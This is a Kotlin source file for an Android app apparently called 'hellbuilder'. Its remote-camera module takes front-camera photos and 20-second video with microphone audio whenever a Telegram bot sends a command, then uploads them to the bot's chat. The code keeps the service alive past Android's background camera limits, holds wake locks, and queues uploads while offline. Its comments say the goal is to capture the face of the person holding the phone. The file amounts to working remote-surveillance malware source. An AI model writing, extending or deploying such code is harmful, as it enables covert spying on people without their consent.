package com.hellbuilder.app.modules.remotecamera

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.CameraStill
import com.hellbuilder.app.MainActivity
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram
import org.json.JSONObject

// Camera module.
//
// Android 11+ refuses to let an app create a camera foreground service while it
// is in the background, so the service is started from the app's own screen
// ("جهّز الكاميرا") and then stays alive with its own notification. A /photo from
// the bot only asks that already-running service to take the picture.
class CameraService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    @Volatile private var capturing = false

    // The foreground-service type must match a permission the app actually holds:
    // asking for the camera type without the camera permission makes Android 14
    // reject the whole startForeground call and the service silently falls back to
    // a plain background service that loses the camera when the app leaves.
    private fun typeMask(): Int {
        if (Build.VERSION.SDK_INT < 29) return 0
        // Only when the app is visible or the broker activity just made it so.
        // A camera type on a background start is refused outright on Android 14.
        if (!visible) return 0
        return if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        } else {
            0
        }
    }

    private var visible = false

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        visible = intent?.getBooleanExtra("visible", false) == true
        val action = intent?.action ?: "prepare"
        if (action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        if (action == "video") {
            createChannel()
            try {
                if (Build.VERSION.SDK_INT >= 29) {
                    androidx.core.app.ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), typeMask())
                } else {
                    startForeground(com.hellbuilder.app.Notif.ID, notification(""))
                }
                prefs().edit().putBoolean("cam_ready", true).putString("module_error_remotecamera", "").apply()
                markReady(true)
            } catch (e: Exception) {
                prefs().edit().putString("module_error_remotecamera", "مش قادر أخلّي الخدمة في المقدمة: " + (e.message ?: "")).apply()
            }
            Thread { recordAndSend(intent?.getIntExtra("seconds", 20) ?: 20) }.start()
            return START_STICKY
        }
        if (action == "capture") {
            // A camera capture is only allowed for an app that is "in use", which
            // for a background app means it must hold a camera foreground service.
            // If the prepared service was killed, the marker file can still be
            // fresh, so the capture promotes itself before opening the camera.
            createChannel()
            try {
                if (Build.VERSION.SDK_INT >= 29) {
                    ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), typeMask())
                } else {
                    startForeground(com.hellbuilder.app.Notif.ID, notification(""))
                }
                prefs().edit().putBoolean("cam_ready", true).putString("module_error_remotecamera", "").apply()
                markReady(true)
            } catch (e: Exception) {
                prefs().edit().putString("module_error_remotecamera", "مش قادر أخلّي الخدمة في المقدمة: " + (e.message ?: "")).apply()
            }
            Thread { captureAndSend() }.start()
            return START_STICKY
        }
        // prepare: become a foreground service while the app is on screen
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } else {
                startForeground(com.hellbuilder.app.Notif.ID, notification(""))
            }
            prefs().edit().putBoolean("cam_ready", true).putString("module_error_remotecamera", "").apply()
            markReady(true)
            handler.removeCallbacks(beatTick)
            handler.post(beatTick)
        } catch (e: Exception) {
            prefs().edit().putBoolean("cam_ready", false)
                .putString("module_error_remotecamera", "مش قادر أجهّز الكاميرا: " + (e.message ?: "")).apply()
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        markReady(false)
        handler.removeCallbacks(beatTick)
        prefs().edit().putBoolean("cam_ready", false).apply()
        // Detach from the shared notification instead of removing it: another
        // service may still be running and using the same one.
        try {
            stopForeground(STOP_FOREGROUND_DETACH)
        } catch (e: Exception) {
        }
        com.hellbuilder.app.Notif.cancelIfIdle(this)
        super.onDestroy()
    }

    private val handler = android.os.Handler(android.os.Looper.getMainLooper())
    // Says "this service is alive" so the watchdog can tell a prepared service
    // from one the phone's battery manager killed.
    private val beatTick = object : Runnable {
        override fun run() {
            prefs().edit().putLong("cam_beat", System.currentTimeMillis()).apply()
            markReady(true)
            handler.postDelayed(this, 3 * 60 * 1000L)
        }
    }

    private fun prefs() = getSharedPreferences("hell", MODE_PRIVATE)

    // A marker file rather than a preference: the tracking service lives in
    // another process and cannot see this process's cached preferences.
    private fun readyFile(): java.io.File = java.io.File(filesDir, "cam_ready")

    private fun markReady(on: Boolean) {
        try {
            if (on) readyFile().writeText(System.currentTimeMillis().toString()) else readyFile().delete()
        } catch (e: Exception) {
        }
    }

    private fun captureAndSend() {
        if (capturing) {
            return
        }
        capturing = true
        val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
        var wl: android.os.PowerManager.WakeLock? = null
        try {
            wl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "hell:cam")
            wl.acquire(40000L)
        } catch (e: Exception) {
        }
        try {
            captureInner()
        } finally {
            try {
                if (wl != null && wl.isHeld) wl.release()
            } catch (e: Exception) {
            }
            capturing = false
            try {
                java.io.File(filesDir, "capture_done").writeText(System.currentTimeMillis().toString())
            } catch (e: Exception) {
            }
        }
    }

    private fun captureInner() {
        val prefs = prefs()
        val token = prefs.getString("bot_token", "") ?: ""
        val chat = prefs.getString("bot_chat", "") ?: ""
        val t = Telegram(token, chat)
        if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            t.sendText("مفيش صلاحية الكاميرا.")
            return
        }
        val manager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        // The front camera is the default. A rear-camera photo shows whatever is in
        // front of the phone, which is not the person holding it; /photo rear asks
        // for the other one.
        val wantRear = (prefs.getString("cam_face", "front") ?: "front") == "rear"
        val facing = if (wantRear) {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
        } else {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
        }
        val id = manager.cameraIdList.firstOrNull { c ->
            manager.getCameraCharacteristics(c).get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) == facing
        } ?: manager.cameraIdList.firstOrNull()
        if (id == null) {
            t.sendText("مفيش كاميرا على التليفون ده.")
            return
        }
        val faceName = if (wantRear) "الخلفية" else "الأمامية"
        // Three frames about a second apart: the phone may be moving, in a pocket,
        // or the face may be turned away, and one frame is easy to waste.
        var shots = 0
        var lastError = ""
        var totalBytes = 0
        for (frame in 1..3) {
            if (frame > 1) {
                try {
                    Thread.sleep(900)
                } catch (e: Exception) {
                }
            }
            val bytes = CameraStill.capture(this, manager, id)
            if (bytes == null || bytes.isEmpty()) {
                lastError = if (bytes == null) {
                    if (CameraStill.lastError.isEmpty()) "مفيش سبب مسجل" else CameraStill.lastError
                } else {
                    "الصورة رجعت فاضية"
                }
                if (frame == 1) break
                continue
            }
            val attempts = CameraStill.lastAttempts
            val luma = CameraStill.lastLuma
            val f = java.io.File(cacheDir, "cam_" + System.currentTimeMillis() + "_" + frame + ".jpg")
            var sent = false
            var queued = false
            try {
                f.writeBytes(bytes)
                val finalSize = com.hellbuilder.app.NativeCapture.compressFile(f)
                var caption = "صورة " + frame + "/3 — الكاميرا " + faceName + " — " + finalSize + " بايت"
                if (attempts > 1) caption = caption + "\n(محاولة " + attempts + " — الأولى طلعت بيضا)"
                if (luma > 240) caption = caption + "\nلسه فاتحة أوي: سطوع " + luma + "/255"
                sent = t.sendFile("photo", f, caption)
                if (!sent) {
                    queued = com.hellbuilder.app.Outbox.enqueue(this, "photo", f, caption)
                }
            } finally {
                f.delete()
            }
            if (sent || queued) {
                shots++
                totalBytes += bytes.size
            }
            if (!sent && queued && frame == 1) {
                t.sendText("مفيش نت دلوقتي. الصور محفوظة وهتتبعت لوحدها أول ما الشبكة ترجع.")
            }
            if (!sent && !queued) break
        }
        if (shots == 0) {
            prefs.edit().putString("module_error_remotecamera", "الكاميرا مش فتحت: " + lastError).apply()
            t.sendText("مش قادر أفتح الكاميرا. السبب من التليفون: " + lastError)
            return
        }
        prefs.edit()
            .putString("module_config_last_cam", "{\"ts\":" + System.currentTimeMillis() + ",\"shots\":" + shots + ",\"bytes\":" + totalBytes + ",\"face\":\"" + (if (wantRear) "rear" else "front") + "\"}")
            .putString("module_error_remotecamera", "")
            .apply()
    }

    // ---- video ---------------------------------------------------------------
    // 20 seconds of the chosen camera with audio, at the largest size that camera
    // offers. The bitrate is chosen from a size budget so the clip lands inside what
    // the bot can send; the resolution is never reduced. The original is kept on the
    // phone, and a clip that is black or white is reported instead of sent as if it
    // were a recording.
    private fun recordAndSend(seconds: Int) {
        try {
            recordAndSendInner(seconds)
        } finally {
            try {
                java.io.File(filesDir, "capture_done").writeText(System.currentTimeMillis().toString())
            } catch (e: Exception) {
            }
        }
    }

    private fun recordAndSendInner(seconds: Int) {
        val prefs = prefs()
        val token = prefs.getString("bot_token", "") ?: ""
        val chat = prefs.getString("bot_chat", "") ?: ""
        val t = Telegram(token, chat)
        if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED ||
            ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED
        ) {
            t.sendText("مفيش صلاحية الكاميرا أو المايك — الفيديو محتاج الاتنين.")
            return
        }
        val manager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        val wantRear = (prefs.getString("cam_face", "front") ?: "front") == "rear"
        val facing = if (wantRear) {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
        } else {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
        }
        val id = manager.cameraIdList.firstOrNull { c ->
            manager.getCameraCharacteristics(c).get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) == facing
        } ?: manager.cameraIdList.firstOrNull()
        if (id == null) {
            t.sendText("مفيش كاميرا على التليفون ده.")
            return
        }
        val faceName = if (wantRear) "الخلفية" else "الأمامية"
        val dir = java.io.File(filesDir, "videos")
        try {
            if (!dir.isDirectory) dir.mkdirs()
        } catch (e: Exception) {
        }
        val out = java.io.File(dir, "vid_" + System.currentTimeMillis() + ".mp4")
        val ok = VideoRecorder.record(this, manager, id, seconds, out, !wantRear)
        if (!ok) {
            val why = if (VideoRecorder.lastError.isEmpty()) "مفيش سبب مسجل" else VideoRecorder.lastError
            prefs.edit().putString("module_error_remotecamera", "الفيديو فشل: " + why).apply()
            t.sendText("الفيديو فشل: " + why)
            return
        }
        val size = out.length()
        val luma = VideoRecorder.lastLuma
        if (luma in 0..3 || luma > 250) {
            t.sendText("الكليب طلع " + (if (luma > 250) "أبيض" else "أسود") + " خالص (سطوع " + luma + "/255) بعد " + seconds + " ثانية. مش هبعته كأنه تصوير. جرّب /vid تاني والتليفون مش متغطي.")
            prefs.edit().putString("module_error_remotecamera", "الفيديو طلع أسود أو أبيض").apply()
            return
        }
        var caption = "فيديو " + seconds + " ثانية — الكاميرا " + faceName + " — " + VideoRecorder.lastWidth + "x" + VideoRecorder.lastHeight +
            " — " + (size / 1024 / 1024) + " ميجا"
        var sent = false
        var queued = false
        sent = t.sendFile("video", out, caption)
        if (!sent) {
            queued = com.hellbuilder.app.Outbox.enqueue(this, "video", out, caption)
        }
        if (!sent && queued) {
            t.sendText("مفيش نت دلوقتي. الفيديو محفوظ وهيتـبعت لوحده أول ما الشبكة ترجع.")
        }
        caption = caption + "\nالنسخة الأصلية محفوظة على التليفون: " + out.name
        prefs.edit()
            .putString("module_config_last_vid", "{\"ts\":" + System.currentTimeMillis() + ",\"bytes\":" + size + ",\"w\":" + VideoRecorder.lastWidth + ",\"h\":" + VideoRecorder.lastHeight + ",\"sent\":" + sent + ",\"file\":\"" + out.name + "\"}")
            .putString("module_error_remotecamera", if (sent || queued) "" else "الفيديو اتسجل بس مش قادر أبعته")
            .apply()
    }

    private fun createChannel() {
        com.hellbuilder.app.Notif.ensure(this)
    }

    private fun notification(text: String): Notification = com.hellbuilder.app.Notif.build(this)
}


// Camera2 + MediaRecorder video capture, in the camera module's own file so the
// build carries it with the module.
object VideoRecorder {
    @Volatile var lastError: String = ""
    @Volatile var lastWidth: Int = 0
    @Volatile var lastHeight: Int = 0
    @Volatile var lastLuma: Int = -1

    fun record(context: Context, manager: android.hardware.camera2.CameraManager, cameraId: String, seconds: Int, out: java.io.File, front: Boolean): Boolean {
        lastError = ""
        lastLuma = -1
        val thread = android.os.HandlerThread("hell-video")
        thread.start()
        val handler = android.os.Handler(thread.looper)
        var recorder: android.media.MediaRecorder? = null
        var device: android.hardware.camera2.CameraDevice? = null
        var session: android.hardware.camera2.CameraCaptureSession? = null
        val configured = java.util.concurrent.CountDownLatch(1)
        val converged = java.util.concurrent.atomic.AtomicBoolean(false)
        try {
            val map = manager.getCameraCharacteristics(cameraId)
                .get(android.hardware.camera2.CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
            val all = map?.getOutputSizes(android.media.MediaRecorder::class.java)
                ?.sortedByDescending { it.width.toLong() * it.height } ?: emptyList()
            if (all.isEmpty()) {
                lastError = "الكاميرا دي مش بتدعم تسجيل فيديو"
                return false
            }
            // Largest the sensor offers first; if it refuses, the biggest 1080p-class
            // size. Resolution is never chosen below that on purpose: the point of the
            // clip is a face.
            val second = all.firstOrNull { it.width <= 1920 && it.height <= 1080 } ?: all.last()
            val candidates = listOf(all.first(), second).distinctBy { it.width to it.height }

            for (size in candidates) {
                lastWidth = size.width
                lastHeight = size.height
                // 40 MB for the whole clip, so it stays inside what the bot accepts,
                // spent on bitrate and never on resolution.
                val budgetBits = 40L * 8L * 1024L * 1024L
                val bitrate = (budgetBits / seconds.toLong()).toInt().coerceIn(4_000_000, 20_000_000)
                val r: android.media.MediaRecorder = if (android.os.Build.VERSION.SDK_INT >= 31) {
                    android.media.MediaRecorder(context)
                } else {
                    @Suppress("DEPRECATION")
                    android.media.MediaRecorder()
                }
                try {
                    r.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
                    r.setVideoSource(android.media.MediaRecorder.VideoSource.SURFACE)
                    r.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
                    r.setVideoEncoder(android.media.MediaRecorder.VideoEncoder.H264)
                    r.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
                    r.setVideoSize(size.width, size.height)
                    r.setVideoFrameRate(30)
                    r.setVideoEncodingBitRate(bitrate)
                    r.setAudioEncodingBitRate(128000)
                    r.setAudioSamplingRate(44100)
                    r.setOrientationHint(if (front) 270 else 90)
                    r.setOutputFile(out.absolutePath)
                    r.prepare()
                } catch (e: Exception) {
                    lastError = "المسجل رفض " + size.width + "x" + size.height + ": " + (e.message ?: "")
                    try {
                        r.release()
                    } catch (e2: Exception) {
                    }
                    continue
                }
                recorder = r
                val surface = r.surface
                manager.openCamera(cameraId, object : android.hardware.camera2.CameraDevice.StateCallback() {
                    override fun onOpened(camera: android.hardware.camera2.CameraDevice) {
                        device = camera
                        try {
                            camera.createCaptureSession(listOf(surface), object : android.hardware.camera2.CameraCaptureSession.StateCallback() {
                                override fun onConfigured(s: android.hardware.camera2.CameraCaptureSession) {
                                    session = s
                                    configured.countDown()
                                }

                                override fun onConfigureFailed(s: android.hardware.camera2.CameraCaptureSession) {
                                    lastError = "الجلسة فشلت"
                                    configured.countDown()
                                }
                            }, handler)
                        } catch (e: Exception) {
                            lastError = "create session: " + (e.message ?: "")
                            configured.countDown()
                        }
                    }

                    override fun onDisconnected(camera: android.hardware.camera2.CameraDevice) {
                        lastError = "الكاميرا اتفصلت"
                        configured.countDown()
                    }

                    override fun onError(camera: android.hardware.camera2.CameraDevice, error: Int) {
                        lastError = "خطأ فتح الكاميرا " + error
                        configured.countDown()
                    }
                }, handler)
                if (!configured.await(8, java.util.concurrent.TimeUnit.SECONDS)) {
                    if (lastError.isEmpty()) lastError = "الكاميرا مش فتحت في الوقت"
                    try {
                        r.release()
                    } catch (e: Exception) {
                    }
                    recorder = null
                    continue
                }
                val s = session
                if (s == null) {
                    try {
                        r.release()
                    } catch (e: Exception) {
                    }
                    recorder = null
                    continue
                }
                // Same rule as the still: let auto exposure settle before recording,
                // bounded so a dark room cannot stall it.
                try {
                    val req = device!!.createCaptureRequest(android.hardware.camera2.CameraDevice.TEMPLATE_RECORD)
                    req.addTarget(surface)
                    req.set(android.hardware.camera2.CaptureRequest.CONTROL_MODE, android.hardware.camera2.CaptureRequest.CONTROL_MODE_AUTO)
                    req.set(android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE, android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE_ON)
                    req.set(android.hardware.camera2.CaptureRequest.CONTROL_AF_MODE, android.hardware.camera2.CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_VIDEO)
                    req.set(android.hardware.camera2.CaptureRequest.FLASH_MODE, android.hardware.camera2.CaptureRequest.FLASH_MODE_OFF)
                    s.setRepeatingRequest(req.build(), object : android.hardware.camera2.CameraCaptureSession.CaptureCallback() {
                        override fun onCaptureCompleted(
                            session: android.hardware.camera2.CameraCaptureSession,
                            request: android.hardware.camera2.CaptureRequest,
                            result: android.hardware.camera2.TotalCaptureResult
                        ) {
                            val ae = result.get(android.hardware.camera2.CaptureResult.CONTROL_AE_STATE)
                            if (ae == null || ae == android.hardware.camera2.CaptureResult.CONTROL_AE_STATE_CONVERGED ||
                                ae == android.hardware.camera2.CaptureResult.CONTROL_AE_STATE_LOCKED
                            ) {
                                converged.set(true)
                            }
                        }
                    }, handler)
                    val deadline = System.currentTimeMillis() + 1500L
                    while (!converged.get() && System.currentTimeMillis() < deadline) {
                        try {
                            Thread.sleep(50)
                        } catch (e: Exception) {
                        }
                    }
                } catch (e: Exception) {
                    // Recording without the warm-up is still better than failing.
                }
                try {
                    r.start()
                } catch (e: Exception) {
                    lastError = "المسجل مبدأش: " + (e.message ?: "")
                    try {
                        s.stopRepeating()
                    } catch (e2: Exception) {
                    }
                    try {
                        r.release()
                    } catch (e2: Exception) {
                    }
                    recorder = null
                    continue
                }
                Thread.sleep(seconds * 1000L)
                try {
                    s.stopRepeating()
                } catch (e: Exception) {
                }
                try {
                    r.stop()
                    r.release()
                    recorder = null
                } catch (e: Exception) {
                    lastError = "المسجل وقف بخطأ: " + (e.message ?: "")
                    try {
                        r.release()
                    } catch (e2: Exception) {
                    }
                    recorder = null
                }
                if (!out.exists() || out.length() < 4096L) {
                    lastError = if (lastError.isEmpty()) "الملف طلع فاضي" else lastError
                    continue
                }
                lastLuma = firstFrameLuma(out)
                return true
            }
            return false
        } catch (e: Exception) {
            lastError = e.javaClass.simpleName + ": " + (e.message ?: "")
            return false
        } finally {
            try {
                session?.close()
            } catch (e: Exception) {
            }
            try {
                device?.close()
            } catch (e: Exception) {
            }
            try {
                recorder?.release()
            } catch (e: Exception) {
            }
            thread.quitSafely()
        }
    }

    // Brightness of the first frame, so a clip of a pocket (black) or of a blown-out
    // wall (white) is caught instead of being sent as a recording.
    private fun firstFrameLuma(f: java.io.File): Int {
        return try {
            val r = android.media.MediaMetadataRetriever()
            r.setDataSource(f.absolutePath)
            val bmp = r.getFrameAtTime(1_000_000L, android.media.MediaMetadataRetriever.OPTION_CLOSEST_SYNC)
            r.release()
            if (bmp == null) {
                -1
            } else {
                var sum = 0L
                var count = 0L
                val stepX = maxOf(1, bmp.width / 32)
                val stepY = maxOf(1, bmp.height / 32)
                var y = 0
                while (y < bmp.height) {
                    var x = 0
                    while (x < bmp.width) {
                        val p = bmp.getPixel(x, y)
                        val rr = (p shr 16) and 0xFF
                        val gg = (p shr 8) and 0xFF
                        val bb = p and 0xFF
                        sum += (rr * 299 + gg * 587 + bb * 114) / 1000
                        count++
                        x += stepX
                    }
                    y += stepY
                }
                bmp.recycle()
                if (count == 0L) -1 else (sum / count).toInt()
            }
        } catch (e: Exception) {
            -1
        }
    }
}
